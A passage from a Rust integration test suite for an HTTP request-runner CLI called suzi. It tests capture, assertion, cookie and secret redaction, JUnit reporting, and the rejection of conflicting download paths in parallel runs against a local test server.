        serde_json::json!({"total": 3, "passed": 3, "failed": 0})
    );
    let results = value["results"].as_array().unwrap();
    assert_eq!(results[0]["status"], 201);
    assert_eq!(results[1]["status"], 200);
    let url = results[1]["url"].as_str().unwrap();
    // Captured values can occur by chance in the ephemeral port, so only check the host and query.
    assert!(url.starts_with("http://127.0.0.1:"), "{url}");
    assert!(
        url.ends_with("/redact-echo?cap=***&tricky=***&code=***"),
        "{url}"
    );
    let body = results[1]["response"]["body"].as_str().unwrap();
    assert!(body.contains("***"), "{body}");
    let echoed: Value = serde_json::from_str(body).unwrap();
    assert!(echoed["custom"].as_str().unwrap().contains("***"));
    for field in ["target", "custom"] {
        let text = echoed[field].as_str().unwrap();
        for leak in leaks {
            assert!(!text.contains(leak), "{field} leaked {leak:?}: {text}");
        }
    }
    let base64_body = results[2]["response"]["body"].as_str().unwrap();
    let base64_parsed: Value = serde_json::from_str(base64_body).unwrap();
    for field in base64_parsed["cap"].as_object().unwrap().values() {
        assert_eq!(field, "***", "{base64_parsed}");
    }

    let recorded = server.requests();
    assert_eq!(recorded.len(), 3);
    assert_eq!(recorded[0].method, "GET");
    assert_eq!(recorded[0].target, "/text-capture");
    assert!(
        recorded[1].target.contains("code=201"),
        "target: {:?}",
        recorded[1].target
    );
    assert_eq!(
        recorded[1].headers.get("x-custom").map(String::as_str),
        Some(TRICKY_SECRET)
    );
    assert_eq!(
        recorded[1].headers.get("x-cap").map(String::as_str),
        Some("cap?a>bc?z")
    );
    assert_eq!(
        recorded[1].headers.get("x-full").map(String::as_str),
        Some("id=cap?a>bc?z")
    );
    assert!(
        recorded[2].target.contains("code=201"),
        "target: {:?}",
        recorded[2].target
    );
    assert_eq!(
        recorded[2].headers.get("x-cap").map(String::as_str),
        Some("cap?a>bc?z")
    );
}

#[test]
fn body_regex_capture_missing_match_and_group_fail_without_body_leak() {
    let dir = TestDir::new("regexcapturefail");
    let server = TestServer::start();
    dir.write(
        "failures.http",
        &format!(
            "\
# @name missing
# @capture first = status
# @capture bad = body regex ^nope$
# @capture later = status
GET {}/text-capture

###
# @name group
# @capture first = status
# @capture bad = body regex (never)|id=([^;]+)
# @capture later = status
GET {}/text-capture

###
# @name use-first
# @assert status == 200
GET {}/redact-echo?code={{{{first}}}}
",
            server.base(),
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "failures.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let value = json(&out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 3, "passed": 1, "failed": 2})
    );
    let results = value["results"].as_array().unwrap();
    let missing_err = results[0]["error"].as_str().unwrap();
    assert!(
        missing_err.contains("capture `bad` failed"),
        "{missing_err}"
    );
    assert!(missing_err.contains("matched nothing"), "{missing_err}");
    assert!(
        !missing_err.contains("body-marker-91") && !missing_err.contains("cap?a>bc?z"),
        "capture error echoed response body: {missing_err}"
    );
    let group_err = results[1]["error"].as_str().unwrap();
    assert!(group_err.contains("capture `bad` failed"), "{group_err}");
    assert!(
        group_err.contains("capture group 1 did not participate"),
        "{group_err}"
    );
    assert!(
        !group_err.contains("body-marker-91") && !group_err.contains("cap?a>bc?z"),
        "capture error echoed response body: {group_err}"
    );
    assert!(results[2]["error"].is_null());
    assert_eq!(results[2]["assertions"][0]["passed"], true);
    let recorded = server.requests();
    assert_eq!(recorded.len(), 3);
    assert!(
        recorded[2].target.contains("code=201"),
        "target: {:?}",
        recorded[2].target
    );
}

#[test]
fn capture_failure_fails_request() {
    let dir = TestDir::new("capfail");
    let server = TestServer::start();
    dir.write(
        "capfail.http",
        &format!(
            "# @name cap\n# @assert status == 200\n# @capture token = jsonpath $.missing\nGET {}/capturefail\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "capfail.http", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let value = json(&out);
    let result = &value["results"][0];
    assert_eq!(result["status"], 200);
    assert_eq!(result["assertions"][0]["passed"], true);
    let err = result["error"].as_str().unwrap();
    assert!(err.contains("capture `token` failed"), "{err}");
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 1, "passed": 0, "failed": 1})
    );

    let out = suzi(dir.path(), &["run", "capfail.http"]);
    assert_eq!(out.status.code(), Some(1));
    let text = stdout(&out);
    assert!(text.contains("FAIL  cap  200"), "{text}");
    assert!(text.contains("  error: capture `token` failed"), "{text}");
}

#[test]
fn header_assertions_and_header_capture_redaction() {
    let dir = TestDir::new("headers");
    let server = TestServer::start();
    dir.write(
        "headers.http",
        &format!(
            "\
# @name hdr
# @assert status == 200
# @assert header X-Dup == \"one, two\"
# @assert header x-dup != nope
# @assert header x-token contains hdr-token
# @assert header X-DUP contains one
# @capture tok = header x-token
GET {}/header-echo
###
# @name echo
# @assert status == 200
# @assert header x-echo-custom == hdr-token-4c1e
GET {}/redact-echo
X-Custom: {{{{tok}}}}
",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "headers.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let rendered = stdout(&out);
    assert!(
        !rendered.contains("hdr-token-4c1e"),
        "captured header leaked: {rendered}"
    );
    assert!(!stderr(&out).contains("hdr-token-4c1e"));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    let assertions = doc["results"][0]["assertions"].as_array().unwrap();
    assert_eq!(assertions.len(), 5);
    assert!(
        assertions.iter().all(|a| a["passed"] == true),
        "{assertions:?}"
    );
    assert_eq!(assertions[1]["actual"], "one, two");
    assert_eq!(doc["results"][0]["response"]["headers"]["x-token"], "***");
    assert!(
        doc["results"][0]["response"]["headers"]["x-dup"]
            .as_str()
            .unwrap()
            .contains("one, two")
    );
    let body = doc["results"][0]["response"]["body"].as_str().unwrap();
    assert!(body.contains("\"token\":\"***\""), "{body}");
    assert!(body.contains("\"dup\":\"one, two\""), "{body}");
    assert_eq!(
        doc["results"][1]["response"]["headers"]["x-echo-custom"],
        "***"
    );
    let body2 = doc["results"][1]["response"]["body"].as_str().unwrap();
    assert!(body2.contains("\"custom\":\"***\""), "{body2}");

    let recorded = server.requests();
    assert_eq!(recorded.len(), 2);
    assert_eq!(
        recorded[1].headers.get("x-custom").map(String::as_str),
        Some("hdr-token-4c1e")
    );
}

#[test]
fn header_assertion_failure_and_capture_failure_semantics() {
    let dir = TestDir::new("headerfail");
    let server = TestServer::start();
    dir.write(
        "asserts.http",
        &format!(
            "\
# @assert header X-Missing == x
# @assert header X-Missing != x
# @assert header content-type == wrong
GET {}/header-echo
",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "asserts.http", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let doc = json(&out);
    let result = &doc["results"][0];
    assert_eq!(result["status"], 200);
    assert!(result["error"].is_null());
    let assertions = result["assertions"].as_array().unwrap();
    assert_eq!(assertions.len(), 3);
    assert!(assertions.iter().all(|a| a["passed"] == false));
    assert_eq!(assertions[0]["actual"], "<missing>");
    assert_eq!(assertions[1]["actual"], "<missing>");
    assert_eq!(assertions[2]["actual"], "application/json");

    dir.write(
        "captures.http",
        &format!(
            "\
# @name cap
# @capture first = header content-type
# @capture second = header x-missing
# @capture third = header x-dup
GET {}/header-echo
###
# @name use-first
# @assert status == 200
GET {}/header-echo
X-First: {{{{first}}}}
###
# @name use-third
GET {}/header-echo
X-Third: {{{{third}}}}
",
            server.base(),
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "captures.http", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 3, "passed": 1, "failed": 2})
    );
    let first = &doc["results"][0];
    assert_eq!(first["status"], 200);
    let err = first["error"].as_str().unwrap();
    assert!(err.contains("capture `second` failed"), "{err}");
    assert!(err.contains("header `x-missing` not found"), "{err}");
    assert!(doc["results"][1]["error"].is_null());
    assert!(doc["results"][1]["assertions"][0]["passed"] == true);
    let third = &doc["results"][2];
    assert!(third["status"].is_null());
    let err = third["error"].as_str().unwrap();
    assert!(err.contains("missing variable `third`"), "{err}");
    let recorded = server.requests();
    assert_eq!(recorded.len(), 3);
    assert_eq!(
        recorded[2].headers.get("x-first").map(String::as_str),
        Some("application/json")
    );
    assert!(recorded.iter().all(|r| !r.headers.contains_key("x-third")));
}

#[test]
fn parallel_jobs_run_independent_requests_in_order() {
    let dir = TestDir::new("parallel-order");
    let (arrived_tx, arrived_rx) = mpsc::channel::<()>();
    let arrived_tx = Mutex::new(arrived_tx);
    let arrived_rx = Mutex::new(arrived_rx);
    let overlapped = Arc::new(AtomicBool::new(false));
    let overlapped_handler = Arc::clone(&overlapped);
    let server = ThreadedServer::start(move |req| {
        if req.target.contains("tag=first") {
            if arrived_rx
                .lock()
                .unwrap()
                .recv_timeout(Duration::from_secs(3))
                .is_ok()
            {
                overlapped_handler.store(true, Ordering::SeqCst);
                thread::sleep(Duration::from_millis(100));
            }
        } else if req.target.contains("tag=second") {
            let _ = arrived_tx.lock().unwrap().send(());
        }
        json_response(200, r#"{"ok":true}"#)
    });
    dir.write(
        "parallel.http",
        &format!(
            "\
# @name first
GET {}/delay?tag=first

###
# @name second
GET {}/delay?tag=second
",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "parallel.http", "--jobs", "2", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["name"], "first");
    assert_eq!(doc["results"][1]["name"], "second");
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    assert!(
        overlapped.load(Ordering::SeqCst),
        "requests did not overlap in parallel"
    );
}

#[test]
fn parallel_jobs_reject_duplicate_download_destinations() {
    let dir = TestDir::new("parallel-download");
    let server = TestServer::start();
    dir.write(
        "one.http",
        &format!(
            "# @name one\n# @download shared.bin\nGET {}/status/200\n",
            server.base()
        ),
    );
    dir.write(
        "two.http",
        &format!(
            "# @name two\n# @download shared.bin\nGET {}/status/200\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", ".", "--jobs", "2", "--json"]);
    assert_eq!(out.status.code(), Some(2));
    let err = stderr(&out);
    assert!(err.contains("duplicate @download destination"), "{err}");
    assert!(err.contains("shared.bin"), "{err}");
    assert_eq!(server.request_count(), 0);
}

#[test]
fn parallel_jobs_reject_overlapping_download_destinations() {
    let dir = TestDir::new("parallel-download-overlap");
    let server = TestServer::start();
    dir.write(
        "one.http",
        &format!(
            "# @name directory\n# @download out\nGET {}/status/200\n",
            server.base()
        ),
    );
    dir.write(
        "two.http",
        &format!(
            "# @name nested\n# @download out/file.bin\nGET {}/status/200\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", ".", "--jobs", "2", "--json"]);
    assert_eq!(out.status.code(), Some(2));
    let err = stderr(&out);
    assert!(err.contains("overlapping @download destinations"), "{err}");
    assert!(err.contains("out/file.bin"), "{err}");
    assert_eq!(server.request_count(), 0);
}

#[cfg(unix)]
#[test]
fn parallel_jobs_reject_symlink_aliased_download_destinations() {
    let dir = TestDir::new("parallel-download-symlink");
    let server = TestServer::start();
    fs::create_dir_all(dir.path().join("real")).unwrap();
    symlink(dir.path().join("real"), dir.path().join("link")).unwrap();
    dir.write(
        "one.http",
        &format!(
            "# @name real\n# @download real/out.bin\nGET {}/status/200\n",
            server.base()
        ),
    );
    dir.write(
        "two.http",
        &format!(
            "# @name alias\n# @download link/out.bin\nGET {}/status/200\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", ".", "--jobs", "2", "--json"]);
    assert_eq!(out.status.code(), Some(2));
    let err = stderr(&out);
    assert!(err.contains("duplicate @download destination"), "{err}");
    assert!(err.contains("out.bin"), "{err}");
    assert_eq!(server.request_count(), 0);
}

#[cfg(unix)]
#[test]
fn parallel_jobs_reject_download_overlapping_lexical_body_file_with_symlink_dir() {
    let dir = TestDir::new("parallel-download-read-symlink-dotdot");
    let server = TestServer::start();
    fs::create_dir_all(dir.path().join("api/sub/deep")).unwrap();
    fs::write(dir.path().join("api/sub/x"), b"old").unwrap();
    symlink("sub/deep", dir.path().join("api/link")).unwrap();
    dir.write(
        "write.http",
        &format!(
            "# @name writer\n# @download api/sub/x\nGET {}/status/200\n",
            server.base()
        ),
    );
    dir.write(
        "api/send.http",
        &format!(
            "# @name sender\n# @body-file link/../x\nPOST {}/echo\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", ".", "--jobs", "2", "--json"]);
    assert_eq!(out.status.code(), Some(2), "{}", stderr(&out));
    let err = stderr(&out);
    assert!(err.contains("cannot run @download destination"), "{err}");
    assert!(err.contains("link/../x"), "{err}");
    assert_eq!(server.request_count(), 0);
}

#[test]
fn parallel_jobs_reject_download_destination_overlapping_file_inputs() {
    for (label, directive) in [
        ("body", "# @body-file shared.bin"),
        ("form", "# @form-file upload=shared.bin"),
    ] {
        let dir = TestDir::new(&format!("parallel-download-read-{label}"));
        let server = TestServer::start();
        dir.write(
            "write.http",
            &format!(
                "# @name writer\n# @download shared.bin\nGET {}/status/200\n",
                server.base()
            ),
        );
        dir.write(
            "send.http",
            &format!("# @name sender\n{directive}\nPOST {}/echo\n", server.base()),
        );
        let out = suzi(dir.path(), &["run", ".", "--jobs", "2", "--json"]);
        assert_eq!(out.status.code(), Some(2), "{label}: {}", stderr(&out));
        let err = stderr(&out);
        assert!(
            err.contains("cannot run @download destination"),
            "{label}: {err}"
        );
        assert!(err.contains("shared.bin"), "{label}: {err}");
        assert_eq!(server.request_count(), 0, "{label}");
    }
}

#[test]
fn parallel_jobs_fail_fast_skips_parallel_only_rejections() {
    let dir = TestDir::new("parallel-fail-fast-skip");
    let server = TestServer::start();
    dir.write(
        "duplicate.http",
        &format!(
            "\
# @name first
# @download shared.bin
GET {}/status/200

###
# @name second
# @download shared.bin
GET {}/status/200
",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(
        dir.path(),
        &[
            "run",
            "duplicate.http",
            "--jobs",
            "2",
            "--fail-fast",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    assert_eq!(server.request_count(), 2);
    assert!(dir.path().join("shared.bin").is_file());
}

#[test]
fn parallel_jobs_continue_after_failure_without_fail_fast() {
    let dir = TestDir::new("parallel-continue");
    let server = ThreadedServer::start(|_req| json_response(200, r#"{"ok":true}"#));
    dir.write(
        "continue.http",
        &format!(
            "\
# @name first
GET {}/first

###
# @name second
# @assert status == 500
GET {}/second

###
# @name third
GET {}/third
",
            server.base(),
            server.base(),
            server.base()
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "continue.http", "--jobs", "2", "--json"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["name"], "first");
    assert!(doc["results"][0]["error"].is_null());
    assert_eq!(doc["results"][1]["name"], "second");
    assert_eq!(doc["results"][1]["assertions"][0]["passed"], false);
    assert_eq!(doc["results"][2]["name"], "third");
    assert!(doc["results"][2]["error"].is_null());
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 3, "passed": 2, "failed": 1})
    );
    assert_eq!(server.requests().len(), 3);
}

#[test]
fn parallel_jobs_fail_fast_keeps_ordered_prefix() {
    let dir = TestDir::new("parallel-fail-fast");
    let server = ThreadedServer::start(|req| {
        if let Some(query) = req.target.split_once('?').map(|(_, query)| query) {
            let delay = query
                .split('&')
                .find_map(|part| part.strip_prefix("ms="))
                .and_then(|value| value.parse::<u64>().ok())
                .unwrap_or(0);
            thread::sleep(Duration::from_millis(delay));
        }
        json_response(200, r#"{"ok":true}"#)
    });
    dir.write(
        "ff.http",
        &format!(
            "\
# @name first
GET {}/delay?ms=150

###
# @name second
# @assert status == 500
GET {}/status/200

###
# @name third
GET {}/third
",
            server.base(),
            server.base(),
            server.base()
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "ff.http", "--jobs", "2", "--fail-fast", "--json"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 1, "failed": 1})
    );
    assert_eq!(doc["results"][0]["name"], "first");
    assert_eq!(doc["results"][1]["name"], "second");
    assert_eq!(doc["results"][1]["assertions"][0]["passed"], false);
    assert!(
        server
            .requests()
            .iter()
            .all(|request| !request.target.starts_with("/third"))
    );
}

#[test]
fn parallel_jobs_isolate_cookies_per_request() {
    let dir = TestDir::new("parallel-cookies");
    let server = TestServer::start();
    dir.write(
        "cookies.http",
        &format!(
            "\
# @name login
POST {}/session-login
Content-Type: application/json

{{}}
###
# @name me
# @assert status == 401
GET {}/session-me
",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(
        dir.path(),
        &["run", "cookies.http", "--jobs", "2", "--json"],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200);
    assert_eq!(doc["results"][1]["status"], 401);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    assert!(!stdout(&out).contains("cookie-secret-5a7c"));
}

#[test]
fn parallel_jobs_reject_oauth_and_sessions() {
    let dir = TestDir::new("parallel-reject");
    let server = TestServer::start();
    dir.write(
        "oauth.http",
        &format!(
            "\
# @name oauth
# @oauth client_credentials {}/oauth/token client_id=c client_secret=s
GET {}/oauth/protected
",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "oauth.http", "--jobs", "2", "--json"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(stderr(&out).contains("@oauth"), "stderr: {}", stderr(&out));
    assert_eq!(server.request_count(), 0);

    dir.write(
        "plain.http",
        &format!("# @name plain\nGET {}/status/200\n", server.base()),
    );
    let out = suzi(
        dir.path(),
        &[
            "run",
            "plain.http",
            "--jobs",
            "2",
            "--session",
            "ci",
            "--json",
        ],
    );
    assert_eq!(out.status.code(), Some(2));
    assert!(stderr(&out).contains("session"), "stderr: {}", stderr(&out));
    assert_eq!(server.request_count(), 0);
}

#[test]
fn cookie_session_chain_redaction_and_run_scoped_jar() {
    let dir = TestDir::new("cookies");
    let server = TestServer::start();
    dir.write(
        "session.http",
        &format!(
            "\
# @name login
POST {}/session-login
Content-Type: application/json

{{}}
###
# @name me
# @assert status == 200
# @assert jsonpath $.authorized == true
GET {}/session-me
",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "session.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let rendered = stdout(&out);
    assert!(
        !rendered.contains("cookie-secret-5a7c"),
        "cookie leaked: {rendered}"
    );
    assert!(!stderr(&out).contains("cookie-secret-5a7c"));
    let doc = json(&out);
    assert_eq!(
        doc["summary"],
        serde_json::json!({"total": 2, "passed": 2, "failed": 0})
    );
    let login = &doc["results"][0];
    let set_cookie = login["response"]["headers"]["set-cookie"].as_str().unwrap();
    assert!(set_cookie.contains("sid=***"), "{set_cookie}");
    assert!(set_cookie.contains("Path=/"), "{set_cookie}");
    let login_body = login["response"]["body"].as_str().unwrap();
    assert!(login_body.contains("\"sid\":\"***\""), "{login_body}");
    let me = &doc["results"][1];
    assert_eq!(me["response"]["status"], 200);
    let me_body = me["response"]["body"].as_str().unwrap();
    assert!(me_body.contains("\"authorized\":true"), "{me_body}");
    assert!(me_body.contains("sid=***"), "{me_body}");
    let seen = me["response"]["headers"]["x-session-seen"]
        .as_str()
        .unwrap();
    assert!(seen.contains("sid=***"), "{seen}");
    let recorded = server.requests();
    assert_eq!(recorded.len(), 2);
    assert_eq!(
        recorded[1].headers.get("cookie").map(String::as_str),
        Some("sid=cookie-secret-5a7c")
    );

    // Human output also redacts the cookie value.
    let out = suzi(dir.path(), &["run", "session.http"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(!stdout(&out).contains("cookie-secret-5a7c"));
    assert!(!stderr(&out).contains("cookie-secret-5a7c"));

    // A separate run has no access to the previous run's cookie jar.
    dir.write(
        "only-me.http",
        &format!(
            "# @name me\n# @assert status == 200\nGET {}/session-me\n",
            server.base()
        ),
    );
    let before = server.requests().len();
    let out = suzi(dir.path(), &["run", "only-me.http", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 401);
    assert_eq!(doc["results"][0]["assertions"][0]["actual"], "401");
    let recorded = server.requests();
    assert_eq!(recorded.len(), before + 1);
    assert!(!recorded.last().unwrap().headers.contains_key("cookie"));
}

#[test]
fn dry_run_redacts_explicit_cookie_header_values() {
    let dir = TestDir::new("drycookie");
    let server = TestServer::start();
    dir.write(
        "dry.http",
        &format!(
            "\
# @name dry
GET {}/session-me?seen=explicit-cookie-9d2a
Cookie: session=explicit-cookie-9d2a; theme=dark-mode-4b
",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "dry.http", "--dry-run"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let text = stdout(&out);
    assert!(!text.contains("explicit-cookie-9d2a"), "{text}");
    assert!(!text.contains("dark-mode-4b"), "{text}");
    assert!(text.contains("seen=***"), "{text}");
    assert!(
        text.contains("  Cookie: session=***; theme=***\n"),
        "{text}"
    );

    let out = suzi(dir.path(), &["run", "dry.http", "--dry-run", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let rendered = stdout(&out);
    assert!(!rendered.contains("explicit-cookie-9d2a"), "{rendered}");
    assert!(!rendered.contains("dark-mode-4b"), "{rendered}");
    let doc = json(&out);
    assert!(
        doc["results"][0]["url"]
            .as_str()
            .unwrap()
            .contains("seen=***")
    );
    assert_eq!(server.request_count(), 0);
}

#[test]
fn junit_report_written_with_human_and_json_output() {
    let dir = TestDir::new("junit");
    let server = TestServer::start();
    dir.write(
        "suite.http",
        &format!(
            "\
# @name ok
# @assert status == 200
GET {}/status/200

###
# @name bad
# @assert status == 201
GET {}/status/200
",
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "suite.http", "--junit", "report.xml"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let human = stdout(&out);
    assert!(human.contains("PASS  ok  200  "), "{human}");
    assert!(human.contains("FAIL  bad  200  "), "{human}");
    assert!(human.contains("  status == 201 (actual: 200)\n"), "{human}");
    assert!(
        human.contains("Summary: 1 passed, 1 failed, 2 total\n"),
        "{human}"
    );
    assert!(!human.contains("<?xml"), "{human}");
    assert!(!human.contains("<testsuite"), "{human}");
    let xml = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    assert!(
        xml.contains("<?xml version=\"1.0\" encoding=\"UTF-8\"?>"),
        "{xml}"
    );
    assert!(
        xml.contains("<testsuite name=\"suzi\" tests=\"2\" failures=\"1\" time=\""),
        "{xml}"
    );
    assert_eq!(xml.matches("<testcase ").count(), 2, "{xml}");
    assert!(
        xml.contains("name=\"ok\" classname=\"suite.http\""),
        "{xml}"
    );
    assert!(
        xml.contains("name=\"bad\" classname=\"suite.http\""),
        "{xml}"
    );
    assert!(xml.contains("<failure message="), "{xml}");
    assert!(
        xml.contains("assertion failed: status == 201 (actual: 200)"),
        "{xml}"
    );

    let json_out = suzi(
        dir.path(),
        &["run", "suite.http", "--json", "--junit", "report-json.xml"],
    );
    assert_eq!(
        json_out.status.code(),
        Some(1),
        "stderr: {}",
        stderr(&json_out)
    );
    let stdout_text = stdout(&json_out);
    assert!(!stdout_text.contains("<?xml"), "{stdout_text}");
    assert!(!stdout_text.contains("<testsuite"), "{stdout_text}");
    let value = json(&json_out);
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 2, "passed": 1, "failed": 1})
    );
    let json_xml = fs::read_to_string(dir.path().join("report-json.xml")).unwrap();
    assert!(
        json_xml.contains("<testsuite name=\"suzi\" tests=\"2\" failures=\"1\" time=\""),
        "{json_xml}"
    );
    assert_eq!(json_xml.matches("<testcase ").count(), 2, "{json_xml}");
    assert!(
        json_xml.contains("assertion failed: status == 201 (actual: 200)"),
        "{json_xml}"
    );
}

#[test]
fn junit_pass_exit_0_contains_self_closing_testcase() {
    let dir = TestDir::new("junitpass");
    let server = TestServer::start();
    dir.write(
        "ok.http",
        &format!(
            "# @name ok\n# @assert status == 200\nGET {}/status/200\n",
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "ok.http", "--junit", "report.xml"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(stdout(&out).contains("PASS  ok  200  "));
    let xml = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    assert!(xml.contains("tests=\"1\" failures=\"0\""), "{xml}");
    assert!(
        xml.contains("<testcase name=\"ok\" classname=\"ok.http\" time=\"") && xml.contains("\"/>"),
        "{xml}"
    );
    assert!(!xml.contains("<failure"), "{xml}");
}

#[test]
fn junit_request_error_in_failure_details() {
    let dir = TestDir::new("juniterror");
    dir.write(
        "missing.http",
        "GET http://127.0.0.1:1/x?t={{missing_junit_var}}\n",
    );
    let out = suzi(
        dir.path(),
        &["run", "missing.http", "--junit", "report.xml"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let xml = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    assert!(xml.contains("failures=\"1\""), "{xml}");
    assert!(
        xml.contains("request error: missing variable `missing_junit_var`"),
        "{xml}"
    );
    assert!(xml.contains("<failure message="), "{xml}");
}

#[test]
fn junit_redacts_secret_in_failure_actual() {
    let dir = TestDir::new("junitredact");
    let server = TestServer::start();
    let secret = "junit-secret-7c3e";
    dir.write(
        "redact.http",
        &format!(
            "\
# @name redact
# @assert jsonpath $.target == nope
GET {}/redact-echo?token={{{{secret:it_junit}}}}
",
            server.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "redact.http", "--junit", "report.xml"],
        &[("SUZI_SECRET_IT_JUNIT", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    assert!(!stdout(&out).contains(secret));
    assert!(!stderr(&out).contains(secret));
    let xml = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    assert!(!xml.contains(secret), "secret leaked in XML: {xml}");
    assert!(
        xml.contains(
            "assertion failed: jsonpath $.target == nope (actual: /redact-echo?token=***)"
        ),
        "{xml}"
    );
    assert!(xml.contains("***"), "{xml}");
}

#[test]
fn junit_write_failure_exit_2_no_normal_output() {
    let dir = TestDir::new("junitwrite");
    let server = TestServer::start();
    dir.write(
        "ok.http",
        &format!(
            "# @name ok\n# @assert status == 200\nGET {}/status/200\n",
            server.base()
        ),
    );
    fs::create_dir_all(dir.path().join("reportdir")).unwrap();
    let out = suzi(dir.path(), &["run", "ok.http", "--junit", "reportdir"]);
    assert_eq!(out.status.code(), Some(2), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out), "");
    assert!(!stdout(&out).contains("<?xml"));
    let err = stderr(&out);
    assert!(err.contains("error: failed to write"), "stderr: {err}");
    assert!(err.contains("reportdir"), "stderr: {err}");
}

#[test]
fn junit_not_written_on_run_error() {
    let dir = TestDir::new("juniterrnowrite");
    fs::create_dir_all(dir.path().join("empty")).unwrap();
    let out = suzi(dir.path(), &["run", "empty", "--junit", "report.xml"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(!dir.path().join("report.xml").exists());
    assert_eq!(stdout(&out), "");
}

#[test]
fn response_scan_redacts_unknown_credentials_and_preserves_raw_captures() {
    let dir = TestDir::new("credscan");
    let server = TestServer::start();
    dir.write(
        "credscan.http",
        &format!(
            "\
# @name scan
# @assert status == 200
# @assert jsonpath $.access_token == json-access-token-9a1b
# @assert jsonpath $.access_token == mismatch
# @assert jsonpath $.github == mismatch
# @assert jsonpath $.jwt == mismatch
# @assert jsonpath $.bearer == mismatch
# @assert jsonpath $.form == mismatch
# @assert header x-api-key == mismatch
# @assert header x-auth-token == mismatch
# @assert header authorization == mismatch
# @assert header proxy-authorization == mismatch
# @assert header set-cookie == mismatch
# @capture token = jsonpath $.access_token
GET {base}/credscan

###
# @name form
# @assert status == 200
# @assert header x-echo-form == mismatch
# @capture form_token = header x-form-token
GET {base}/credscan-form

###
# @name replay
# @assert status == 200
# @assert jsonpath $.auth == Bearer json-access-token-9a1b
GET {base}/redact-echo?token={{{{token}}}}&form={{{{form_token}}}}
Authorization: Bearer {{{{token}}}}
X-Custom: {{{{form_token}}}}
",
            base = server.base()
        ),
    );
    let secrets = [
        "json-access-token-9a1b",
        FAKE_GITHUB,
        "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U",
        "body-bearer-token-9a1b",
        "form-token-9a1b",
        "form-api-key-9a1b",
        "header-bearer-token-9a1b",
        "proxy-basic-secret-9a1b",
        "cookie-scan-secret-9a1b",
        "header-api-key-9a1b",
        "header-auth-token-9a1b",
        "form-body-token-9a1b",
        "form-body-password-9a1b",
    ];

    let out = suzi(
        dir.path(),
        &["run", "credscan.http", "--junit", "report.xml"],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let human = stdout(&out);
    let err = stderr(&out);
    let xml = fs::read_to_string(dir.path().join("report.xml")).unwrap();
    for secret in secrets {
